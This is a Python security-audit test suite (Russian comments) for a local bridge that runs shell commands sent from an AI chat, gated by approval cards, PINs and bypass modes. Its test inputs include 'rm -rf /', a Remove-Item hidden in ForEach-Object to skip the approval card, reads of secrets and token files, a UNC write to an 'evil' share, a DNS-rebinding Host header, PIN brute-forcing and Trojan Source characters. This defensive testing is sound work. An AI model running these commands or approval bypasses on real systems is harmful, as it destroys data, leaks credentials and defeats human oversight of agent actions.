@case("G08", "runtime", "_JOBS_RE: валидный status", "@local jobs status cmd_0123456789", "match", "Low")
def _():
    m = RT.is_jobs_command("@local jobs status cmd_0123456789")
    return (bool(m), bool(m))


@case("G10", "runtime", "jobs type: допускается только в NEEDS_INPUT", "state=RUNNING", "отказ", "Critical")
def _():
    typed = []
    rec = SimpleNamespace(id="cmd_0123456789", state="RUNNING", raw="ping x", command="ping x", exit_code=None,
                          prompt_hint=None, output_tail="", created=time.time(), finished=None, used_aliases=set())
    ctx.runner = SimpleNamespace(records={rec.id: rec}, current_id=rec.id, type_text=lambda t, submit=True: typed.append(t),
                                 busy=lambda: True)
    ctx.journal = Journal(TMP / "logs"); ctx.vault = VAULT
    ctx.bus = RT.EventBus(); ctx.exec_done_published = set()
    r = asyncio.run(RT.handle_jobs("type", rec.id, "Remove-Item C:\\x", "zai"))
    return (f"typed={typed}", not typed)

@case("G11", "runtime", "_chat_tail: усечение 'пропущено N' при head*2 > max (мисконфиг)", "max=1500, head=900, len=1600", "N>=0 в сообщении об усечении", "Low")
def _():
    ctx.cfg = {"output": {"chat_max_chars": 1500, "chat_head_chars": 900}}
    out = RT._chat_tail("a" * 1600)
    return (f"len={len(out)}, отрицательное N: {'пропущено -' in out}", "пропущено -" not in out)

@case("G12", "runtime", "_chat_tail: граница len == max_chars", "len=1500", "без усечения", "Low")
def _():
    ctx.cfg = {"output": {"chat_max_chars": 1500, "chat_head_chars": 700}}
    out = RT._chat_tail("a" * 1500)
    return (len(out), len(out) == 1500)

@case("G13", "runtime", "_chat_tail: None/пусто", "None", "'(нет вывода)'", "Low")
def _():
    ctx.cfg = {"output": {"chat_max_chars": 1500, "chat_head_chars": 700}}
    return (RT._chat_tail(None), RT._chat_tail(None) == "(нет вывода)")

@case("G14", "runtime", "bypass soft: destructive и prod не разрешены", "soft", "False/False", "High")
def _():
    ctx.bypass = RT.BypassState(); ctx.bypass.on("soft", True)
    ctx.registry = REG
    d = SimpleNamespace(tier="destructive", target_name="vps1")
    p = SimpleNamespace(tier="reversible", target_name="prod1")
    return (f"{RT.bypass_allows(d)}/{RT.bypass_allows(p)}", not RT.bypass_allows(d) and not RT.bypass_allows(p))

@case("G15", "runtime", "bypass soft: пропускает reversible (контроль)", "soft", "True", "High")
def _():
    ctx.bypass = RT.BypassState(); ctx.bypass.on("soft", False)
    return (RT.bypass_allows(SimpleNamespace(tier="reversible", target_name="vps1")), True)

@case("G16", "runtime", "bypass soft + en-dash Remove-Item: исполнится без карточки", "@local Remove-Item x –Recurse", "карточка (destructive)", "High")
def _():
    ctx.bypass = RT.BypassState(); ctx.bypass.on("soft", False)
    p = plan("@local Remove-Item C:\\x –Recurse –Force")
    it = p.items[0]
    return (f"tier={it.tier}, bypass_allows={RT.bypass_allows(it)}", not RT.bypass_allows(it))

ctx.approvals = ApprovalStore(); ctx.history = RT.History(TMP / "logs"); ctx.journal = Journal(TMP / "logs")
ctx.bypass = RT.BypassState(); ctx.vault = VAULT

def Gf(title, path, ok_expected, sev="Low"):
    global cid
    cid += 1
    @case(f"G2{cid:02d}", "files", title, path, "принят" if ok_expected else "отклонён", sev)
    def _():
        try:
            RT._create_file_approval(path, "x")
            return ("принят", ok_expected)
        except RT.FileValidationError:
            return ("отклонён", not ok_expected)

Gf("относительный путь", "relative\\a.txt", False)
Gf("обход .. в пути (docs: self-edit допускает)", "C:\\a\\..\\b.txt", True)
Gf("UNC-путь (NTLM-утечка при записи)", "\\\\evil\\share\\f.txt", False, "Medium")
Gf("NTFS ADS C:\\a:stream", "C:\\a.txt:hidden", False, "Low")
Gf("перевод строки в пути", "C:\\a\nb.txt", False, "Low")
Gf("символ '*'", "C:\\a*.txt", False, "Low")

# ============================================================ H. HTTP (TestClient)
from fastapi.testclient import TestClient
from server.main import app

TOKEN = "test-token-FAKE"
EXT_ID = "abcdefghijklmnopabcdefghijklmnop"

def fresh_ctx(runner=None):
    ctx.cfg = {"auth": {"header": "X-Bridge-Token", "token": TOKEN, "extension_id": EXT_ID},
               "output": {"chat_max_chars": 1500, "chat_head_chars": 700, "tail_lines": 40},
               "paths": {"log_dir": str(TMP / "logs")}, "terminal": {}}
    ctx.paused = False
    ctx.journal = Journal(TMP / "logs"); ctx.history = RT.History(TMP / "logs")
    ctx.approvals = ApprovalStore(mask_fn=VAULT.mask)
    ctx.vault = VAULT; ctx.registry = REG; ctx.pipeline = PIPE
    ctx.stats = __import__("server.router.policy", fromlist=["SessionStats"]).SessionStats()
    ctx.bypass = RT.BypassState(); ctx.bus = RT.EventBus(); ctx.exec_done_published = set()
    ctx.session = SimpleNamespace(is_alive=lambda: True, ready=threading.Event(), cols=110, rows=30, raw=vt.OutputCapture(), resize=lambda r, c: None)
    rec = ExecRecord(id="cmd_0000000000", command="Get-Date", state="DONE", exit_code=0, output_tail="ok")
    started = []
    ctx.runner = runner or SimpleNamespace(records={rec.id: rec}, current_id=None, busy=lambda: False,
                                           start=lambda c, raw="", used_aliases=None: (started.append(c), rec.id)[1],
                                           interrupt=lambda: False)
    return started

def client(base="http://127.0.0.1:8765", raise_exc=False):
    return TestClient(app, base_url=base, raise_server_exceptions=raise_exc)

H = {"X-Bridge-Token": TOKEN}

@case("H01", "http", "/api/boot: DNS-rebinding (Host=evil.example, Sec-Fetch-Site=same-origin)", "Host: evil.example:8765", "403", "High")
def _():
    fresh_ctx()
    r = client("http://evil.example:8765").get("/api/boot", headers={"Sec-Fetch-Site": "same-origin"})
    return (r.status_code, r.status_code == 403)

@case("H03", "http", "/api/boot: легитимный same-origin (контроль)", "127.0.0.1:8765", "200", "High")
def _():
    r = client().get("/api/boot", headers={"Sec-Fetch-Site": "same-origin"})
    return (r.status_code, r.status_code == 200)

@case("H04", "http", "/api/boot: кросс-сайт без заголовков", "none", "403", "High")
def _():
    r = client().get("/api/boot", headers={"Sec-Fetch-Site": "cross-site"})
    return (r.status_code, r.status_code == 403)

@case("H05", "http", "Токен: неверный -> 403", "X-Bridge-Token: wrong", "403", "High")
def _():
    r = client().get("/api/health", headers={"X-Bridge-Token": "wrong"})
    return (r.status_code, r.status_code == 403)

@case("H06", "http", "Токен: не-ASCII значение -> 403 (а не 500)", "X-Bridge-Token: é (latin-1)", "403", "Low")
def _():
    r = client().get("/api/health", headers=[(b"x-bridge-token", "é".encode("latin-1"))])
    return (r.status_code, r.status_code == 403)

@case("H07", "http", "Токен: отсутствует -> 403", "нет заголовка", "403", "High")
def _():
    r = client().get("/api/health")
    return (r.status_code, r.status_code == 403)

@case("H08", "http", "/ext/exec: Origin обязателен", "без Origin", "403", "High")
def _():
    fresh_ctx()
    r = client().post("/ext/exec", headers=H, json={"raw": "@local Get-Date", "msg_hash": "h1"})
    return (r.status_code, r.status_code == 403)

@case("H09", "http", "/ext/exec: Origin чужого расширения", "chrome-extension://<другой id>", "403 (docs: проверка ID)", "Low")
def _():
    fresh_ctx(); RT._ext_seen.clear()
    r = client().post("/ext/exec", headers={**H, "Origin": "chrome-extension://zzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzz"},
                      json={"raw": "@local ls", "msg_hash": "h-other"})
    return (r.status_code, r.status_code == 403)

@case("H10", "http", "/api/approve: не-ASCII пин -> 403, карточка сохраняется", "typed='é'", "403 и карточка в очереди", "Medium")
def _():
    fresh_ctx()
    it = plan("@local touch x").items[0]
    ap = ctx.approvals.add("@local touch x", it)
    r = client().post("/api/approve", headers=H, json={"id": ap.id, "typed": "é"})
    return (f"status={r.status_code}, карточка осталась={ctx.approvals.get(ap.id) is not None}",
            r.status_code == 403 and ctx.approvals.get(ap.id) is not None)

@case("H11", "http", "/api/approve: перебор 2-значного пина без блокировки", "00..99", "блокировка после N попыток (инфо: пин = защита от промаха, виден в /api/state)", "Low")
def _():
    started = fresh_ctx()
    it = plan("@local touch x").items[0]
    ap = ctx.approvals.add("@local touch x", it)
    c = client(); tries = 0; status = None
    for g in range(100):
        tries += 1
        r = c.post("/api/approve", headers=H, json={"id": ap.id, "typed": f"{g:02d}"})
        status = r.status_code
        if status == 200:
            break
    return (f"пин подобран за {tries} попыток (статус {status}), исполнено={started}", status != 200)

@case("H12", "http", "/api/approve: пин неверный -> 403 и карточка жива", "typed=99/..", "403", "High")
def _():
    fresh_ctx()
    it = plan("@local touch x").items[0]
    ap = ctx.approvals.add("@local touch x", it)
    wrong = "00" if ap.code != "00" else "01"
    r = client().post("/api/approve", headers=H, json={"id": ap.id, "typed": wrong})
    return (r.status_code, r.status_code == 403 and ctx.approvals.get(ap.id) is not None)

@case("H13", "http", "bypass_soft-карточка остаётся без-пинной после выключения bypass", "bypass off, typed=None", "403 (нужен пин)", "Medium")
def _():
    started = fresh_ctx()
    ctx.bypass.on("soft", False)
    it = plan("@local touch x").items[0]
    ap = ctx.approvals.add("@local touch x", it, bypass_soft=True)
    client().post("/api/bypass/off", headers=H)
    r = client().post("/api/approve", headers=H, json={"id": ap.id})
    return (f"status={r.status_code}, исполнено={bool(started)}", r.status_code == 403)

@case("H14", "http", "Пин возвращается в reply_text для чата (/ext/exec)", "мутация из чата", "пин не отдаётся модели (инфо: by design, пин виден на карточке)", "Low")
def _():
    fresh_ctx(); RT._ext_seen.clear()
    r = client().post("/ext/exec", headers={**H, "Origin": "chrome-extension://" + EXT_ID},
                      json={"raw": "@local touch x", "msg_hash": "h-pin"})
    code = next(iter(ctx.approvals.view()), {}).get("code", "??")
    leaked = code in (r.json().get("reply_text") or "")
    return (f"reply_text содержит пин: {leaked}", not leaked)

@case("H15", "http", "/ext/exec: пустой raw из пробелов", "'   '", "422/отклонено", "Low")
def _():
    fresh_ctx(); RT._ext_seen.clear()
    r = client().post("/ext/exec", headers={**H, "Origin": "chrome-extension://" + EXT_ID},
                      json={"raw": "   ", "msg_hash": "h-empty"})
    return (f"{r.status_code} cards={len(ctx.approvals.view())}", len(ctx.approvals.view()) == 0)

@case("H16", "http", "/ext/exec: RecursionError в RouterOS JSON -> 500", "-d '[[[...3000...]]]'", "422/отказ", "Medium")
def _():
    fresh_ctx(); RT._ext_seen.clear()
    cmd = "@mt -X POST -d '" + "[" * 3000 + "]" * 3000 + "' /x"
    r = client().post("/ext/exec", headers={**H, "Origin": "chrome-extension://" + EXT_ID},
                      json={"raw": cmd, "msg_hash": "h-rec"})
    return (r.status_code, r.status_code in (200, 422))

@case("H17", "http", "/api/exec: пауза -> 429", "paused", "429", "High")
def _():
    fresh_ctx(); ctx.paused = True
    r = client().post("/api/exec", headers=H, json={"raw": "@local Get-Date"})
    ctx.paused = False
    return (r.status_code, r.status_code == 429)

@case("H18", "http", "/api/exec: auto-команда исполняется", "@local Get-Date", "200 executed", "High")
def _():
    started = fresh_ctx()
    r = client().post("/api/exec", headers=H, json={"raw": "@local Get-Date"})
    return (f"{r.status_code} started={started}", r.status_code == 200 and started == ["Get-Date"])

@case("H19", "http", "/api/exec: мутация -> awaiting_approval", "@local touch x", "awaiting", "High")
def _():
    fresh_ctx()
    r = client().post("/api/exec", headers=H, json={"raw": "@local touch x"})
    return (r.json().get("status"), r.json().get("status") == "awaiting_approval")

@case("H20", "http", "/api/exec: ForEach-Object-обход исполняется БЕЗ карточки", "@local Get-Date | ForEach-Object { Remove-Item ... }", "карточка", "Critical")
def _():
    started = fresh_ctx()
    r = client().post("/api/exec", headers=H, json={"raw": "@local Get-Date | ForEach-Object { Remove-Item C:\\data\\important.txt }"})
    return (f"{r.status_code}, started={started}", not started)

@case("H21", "http", "/api/exec: 8001 символ -> 422", "len=8001", "422", "Low")
def _():
    fresh_ctx()
    r = client().post("/api/exec", headers=H, json={"raw": "a" * 8001})
    return (r.status_code, r.status_code == 422)

@case("H22", "http", "/api/exec: 4001 символ -> 422 (validate)", "len=4001", "422", "Low")
def _():
    fresh_ctx()
    r = client().post("/api/exec", headers=H, json={"raw": "@local " + "a" * 4001})
    return (r.status_code, r.status_code == 422)

@case("H23", "http", "/api/term/resize: границы", "rows=9", "422", "Low")
def _():
    fresh_ctx()
    r = client().post("/api/term/resize", headers=H, json={"rows": 9, "cols": 80})
    return (r.status_code, r.status_code == 422)

@case("H24", "http", "/api/history?limit=-1", "limit=-1", "400/422 или пусто", "Low")
def _():
    fresh_ctx()
    for i in range(5):
        ctx.history.add({"raw": f"c{i}"})
    r = client().get("/api/history?limit=-1", headers=H)
    return (f"{r.status_code}, items={len(r.json()['items'])}", len(r.json()["items"]) == 0)

@case("H25", "http", "watchdog.ps1: зашитый токен dev-token-1 не совпадает с токеном сервера", "scripts/watchdog.ps1", "токен читается из token.secret", "High", static=True)
def _():
    wd = (ROOT / "scripts/watchdog.ps1").read_text(encoding="utf-8-sig", errors="ignore")
    tok = (ROOT / "config/token.secret").read_text().strip()
    hardcoded = "dev-token-1" in wd
    mismatch = tok != "dev-token-1"
    return (f"hardcoded={hardcoded}, совпадает с реальным={not mismatch}", not (hardcoded and mismatch))

@case("H26", "http", "app.yaml: комментарии в mojibake (UTF-8 → cp1251)", "config/app.yaml", "читаемые комментарии", "Low", static=True)
def _():
    t = (ROOT / "config/app.yaml").read_text(encoding="utf-8")
    return ("mojibake" if "Р" in t and "С" in t and "РѕР" in t else "ok", "РѕР" not in t)

@case("H27", "http", "log_dir относителен CWD, а не ROOT", "paths.log_dir='logs'", "абсолютный путь от ROOT", "Medium", static=True)
def _():
    from server.config import load_config
    ld = load_config()["paths"]["log_dir"]
    return (ld if os.path.isabs(ld) else f"относительный: {ld}", os.path.isabs(ld))

@case("H28", "http", "_watch_configs: FileNotFoundError между exists() и stat() убивает поток", "атомарная замена файла", "поток переживает", "Medium", static=True)
def _():
    src = (ROOT / "server/main.py").read_text(encoding="utf-8")
    body = src.split("def _watch_configs")[1].split("def _probe")[0]
    return ("нет try/except вокруг stat()", "try:" in body.split("while True")[1])

# ============================================================ I. Стресс policy / regex
@case("I01", "stress", "policy.classify: 20 000 команд (пропускная способность)", "20k x 60 симв.", "< 5 c", "Low")
def _():
    pe = PolicyEngine(POLICIES); tgt = REG.lookup("vps1")
    t = time.perf_counter()
    for i in range(20000):
        pe.classify(tgt, f"ls -la /var/log/app{i} | grep err; echo done")
    dt = time.perf_counter() - t
    return (f"{dt:.2f} c", dt < 5)

@case("I02", "stress", "ReDoS: паттерны на 4000-символьных враждебных строках", "6 строк x все regex", "каждая < 0.5 c", "Medium")
def _():
    pe = PolicyEngine(POLICIES); tgt = REG.lookup("vps1")
    evil = ["a" * 4000, "-" * 4000, "journalctl " + "-" * 3990, "Remove-Item " * 330, "find " + "-x " * 1300, "journalctl -a " * 280]
    worst = 0
    for s in evil:
        t = time.perf_counter(); pe.classify(tgt, s); worst = max(worst, time.perf_counter() - t)
    return (f"worst={worst*1000:.1f} мс", worst < 0.5)

@case("I03", "stress", "_split_segments: 4000 разделителей и вложенные кавычки", "';'*4000", "без рекурсии/исключений", "Low")
def _():
    r = _split_segments(";" * 4000 + "'" * 3999)
    r2 = _split_segments("(" * 4000 + ")" * 4000)
    return (f"{len(r)} сегм.", True)

@case("I04", "stress", "_split_segments: неэкранированная кавычка маскирует остаток", "echo 'a; rm -rf /", "destructive", "High")
def _():
    pe = PolicyEngine(POLICIES)
    d = pe.classify(REG.lookup("vps1"), "echo 'a; rm -rf /")
    return (d.tier, d.tier == "destructive")

@case("I05", "stress", "Pipeline.plan: 1000 параллельных plan() в потоках", "16 потоков", "без исключений", "Medium")
def _():
    errs = []
    def w():
        try:
            for _i in range(60):
                plan("@vps1 ls -la | grep x")
        except Exception as e:
            errs.append(e)
    ts = [threading.Thread(target=w) for _ in range(16)]
    [t.start() for t in ts]; [t.join() for t in ts]
    return (errs or "ok", not errs)

@case("I06", "stress", "ApprovalStore: 20 000 карточек без TTL/лимита", "add x 20000", "есть лимит", "Medium")
def _():
    s = ApprovalStore(); it = plan("@local touch x").items[0]
    for i in range(20000):
        s.add(f"@local touch {i}", it)
    return (f"{len(s._pending)} карточек в памяти", len(s._pending) <= 1000)

@case("I07", "stress", "ApprovalStore: пины — только 100 вариантов", "5000 карточек", ">= 1000 различных кодов (инфо)", "Low")
def _():
    s = ApprovalStore(); it = plan("@local touch x").items[0]
    codes = {s.add("x", it).code for _i in range(5000)}
    return (f"{len(codes)} различных кодов", len(codes) >= 1000)

# ============================================================ J. Дополнительные сценарии
A("чтение config\\secrets.yaml — auto", r"@local Get-Content config\secrets.yaml", "не auto", NOT_AUTO, "Critical")
A("чтение config\\token.secret — auto", r"@local Get-Content config\token.secret", "не auto", NOT_AUTO, "Critical")
A("cat config/secrets.yaml (ssh-цель)", "@vps1 cat ~/agent-bridge/config/secrets.yaml", "не auto", NOT_AUTO, "High")

@case("F11", "runner", "вывод cat secrets.yaml: секрет, не использованный в команде, не маскируется", "Get-Content config\\secrets.yaml", "{{p_mt}} вместо значения", "Critical")
def _():
    s = FakeSession(); r = ExecRunner(s, CFG, Journal(TMP / "logs"), mask_fn=MASKF)
    eid = r.start("Get-Content config\\secrets.yaml"); n = r.records[eid].nonce
    s.capture.feed("secrets:\r\n  p_mt: Rtr0.Pass1\r\n  p_win: Pa$$w0rd1\r\n__RDY_" + n + "_0__\r\n"); time.sleep(0.5)
    t = r.records[eid].output_tail or ""
    leaked = [v for v in ("Rtr0.Pass1", "Pa$$w0rd1") if v in t]
    return (f"утекло значений: {len(leaked)}", not leaked)

@case("F12", "runner", "NEEDS_INPUT определяется после тишины", "prompt 'Continue? [Y/n]'", "state=NEEDS_INPUT", "Medium")
def _():
    s = FakeSession(); s.quiet_seconds = lambda: 5.0
    r = ExecRunner(s, dict(CFG, terminal={"hard_timeout": 30, "quiet_timeout": 3.0}), Journal(TMP / "logs"))
    eid = r.start("apt install x"); s.capture.feed("Continue? [Y/n] "); time.sleep(0.6)
    st = r.records[eid].state; r.interrupt(); time.sleep(0.4)
    return (st, st == "NEEDS_INPUT")

# --- TerminalSession с фейковым PTY
import server.terminal.session as SESS
class FakeProc:
    def __init__(self): self.q = []; self.alive = True; self.pid = 4242
    def read(self, n):
        if self.q: return self.q.pop(0)
        time.sleep(0.01); return ""
    def isalive(self): return self.alive
    def write(self, s): pass
    def setwinsize(self, r, c): pass
    def terminate(self, force=False): self.alive = False
def make_session():
    fp = FakeProc()
    SESS.PtyProcess = SimpleNamespace(spawn=lambda *a, **k: fp)
    return SESS.TerminalSession("x"), fp

@case("E26", "stress", "Reader: VT-последовательность `ESC[2;B` (pyte TypeError) не должна убивать сессию", "'hello \\x1b[2;B world'", "сессия жива, ' world' захвачен", "Medium")
def _():
    sess, fp = make_session()
    fp.q.append("hello \x1b[2;B world\r\n"); time.sleep(0.4)
    fp.q.append("next\r\n"); time.sleep(0.3)
    cap = sess.capture.since(0)
    alive = sess.is_alive(); sess.close()
    return (f"alive={alive}, 'next' захвачен={'next' in cap}", alive and "next" in cap)

@case("E27", "stress", "Reader: маркер __BRIDGE_READY__ разрезан границей чанков", "'__BRIDGE_REA'+'DY__'", "ready.is_set()", "Medium")
def _():
    sess, fp = make_session()
    fp.q.append("__BRIDGE_REA"); time.sleep(0.2); fp.q.append("DY__\r\n"); time.sleep(0.4)
    ok = sess.ready.is_set(); sess.close()
    return (f"ready={ok}", ok)

@case("E28", "stress", "Reader: UTF-8 суррогатные/мусорные байты не роняют reader", "bytes 0xff,0xfe", "alive", "Low")
def _():
    sess, fp = make_session()
    fp.q.append(b"\xff\xfe abc\r\n"); time.sleep(0.4)
    alive = sess.is_alive(); sess.close()
    return (alive, alive)

# --- Trojan Source / невидимые символы в командах (карточка подтверждения показывает raw)
Bv("RLO U+202E (визуальная подмена в карточке)", "echo safe \u202egnihtemos", "invisible_chars", "Medium")
Bv("zero-width space U+200B", "ls\u200b -la", "invisible_chars", "Low")
Bv("BOM U+FEFF внутри команды", "ls\ufeff", "invisible_chars", "Low")
Bv("NBSP U+00A0 (Monaco) допустим как пробел", "ls\u00a0-la", "control_chars", "Low", present=False)

# --- Типы входных данных API (pydantic): всё мусорное должно давать 422, не 500
def Tf(title, path, payload, sev="Medium", ok_codes=(422,)):
    global cid
    cid += 1
    @case(f"T{cid:03d}", "types", title, f"POST {path} {str(payload)[:60]}", f"status in {ok_codes}", sev)
    def _():
        fresh_ctx()
        r = client().post(path, headers=H, json=payload)
        return (r.status_code, r.status_code in ok_codes)

for name, val in [("int", 123), ("float", 1.5), ("list", ["a"]), ("dict", {"a": 1}), ("None", None), ("bool", True), ("огромный int", 10**30)]:
    Tf(f"/api/exec raw={name}", "/api/exec", {"raw": val}, ok_codes=(422,))
for name, val in [("'abc'", "abc"), ("-1", -1), ("121", 121), ("float 1.5", 1.5), ("2**63", 2**63), ("None", None), ("список", [1])]:
    Tf(f"/api/exec wait_seconds={name}", "/api/exec", {"raw": "@local Get-Date", "wait_seconds": val}, ok_codes=(422, 200))
Tf("/api/exec: пустая строка raw", "/api/exec", {"raw": ""})
Tf("/api/approve: id=None", "/api/approve", {"id": None})
Tf("/api/approve: typed=int", "/api/approve", {"id": "x", "typed": 12}, ok_codes=(422, 200, 403))
Tf("/api/approve: id=список", "/api/approve", {"id": ["a"]})
Tf("/api/term/resize: cols='100' (строка-число)", "/api/term/resize", {"rows": "30", "cols": "100"}, ok_codes=(200, 422))
Tf("/api/term/resize: cols=1e9", "/api/term/resize", {"rows": 30, "cols": 10**9})
Tf("/api/bypass/on: level=SOFT (регистр)", "/api/bypass/on", {"level": "SOFT"})
Tf("/api/bypass/on: prod_ok='yes'", "/api/bypass/on", {"level": "full", "prod_ok": "yes"}, ok_codes=(200, 422))
Tf("/api/file: path='ab' (слишком короткий)", "/api/file", {"path": "ab", "content": "x"})
Tf("/api/file: content=2_000_001 символ", "/api/file", {"path": "C:\\a.txt", "content": "x" * 2_000_001})
Tf("/api/type: text=list", "/api/type", {"text": ["a"]})
Tf("/api/type: text 4001 символ", "/api/type", {"text": "a" * 4001})
Tf("/api/exec: невалидный JSON (текст)", "/api/exec", "not-json-but-string", ok_codes=(422,))

@case("T100", "types", "/api/exec: Unicode-мусор в raw (эмодзи, RTL, нулевой ширины)", "@local echo 😀‏​", "не 500", "Medium")
def _():
    fresh_ctx()
    r = client().post("/api/exec", headers=H, json={"raw": "@local echo \U0001F600\u200f\u200b"})
    return (r.status_code, r.status_code != 500)

@case("T101", "types", "lone surrogate в raw (JSON \\ud83d): ответ 422, а не 500", "{\"raw\": \"@local echo \\ud83d\"}", "422 (runner не busy)", "Low")
def _():
    s = FakeSession(); r = ExecRunner(s, CFG, Journal(TMP / "logs"), mask_fn=MASKF)
    fresh_ctx(runner=r)
    resp = client().post("/api/exec", headers=H, content=b'{"raw": "@local echo \\ud83d"}',
                         headers_extra=None) if False else client().post(
        "/api/exec", headers={**H, "Content-Type": "application/json"}, content=b'{"raw": "@local echo \\ud83d"}')
    time.sleep(0.3)
    return (f"status={resp.status_code}, busy={r.busy()}", resp.status_code == 422 and not r.busy())

@case("T102", "types", "lone surrogate в /api/file content -> не 500", "content='\\ud83d'", "422", "Low")
def _():
    fresh_ctx()
    resp = client().post("/api/file", headers={**H, "Content-Type": "application/json"},
                         content=b'{"path": "C:\\\\a.txt", "content": "\\ud83d"}')
    return (resp.status_code, resp.status_code in (422, 200))


if __name__ == "__main__":
    out = Path(os.environ.get("AUDIT_OUT", "/home/claude/audit/results.json"))
    for i, r in enumerate(RESULTS, 1):
        r["id"] = f"TC-{i:03d}"
    out.write_text(json.dumps(RESULTS, ensure_ascii=False, indent=1), encoding="utf-8")
    total = len(RESULTS)
    fails = [r for r in RESULTS if r["status"] == "FAIL"]
    print(f"TOTAL={total} PASS={total - len(fails)} FAIL={len(fails)}")
    from collections import Counter
    print(Counter(r["sev"] for r in fails))
    print(Counter(r["cat"] for r in fails))
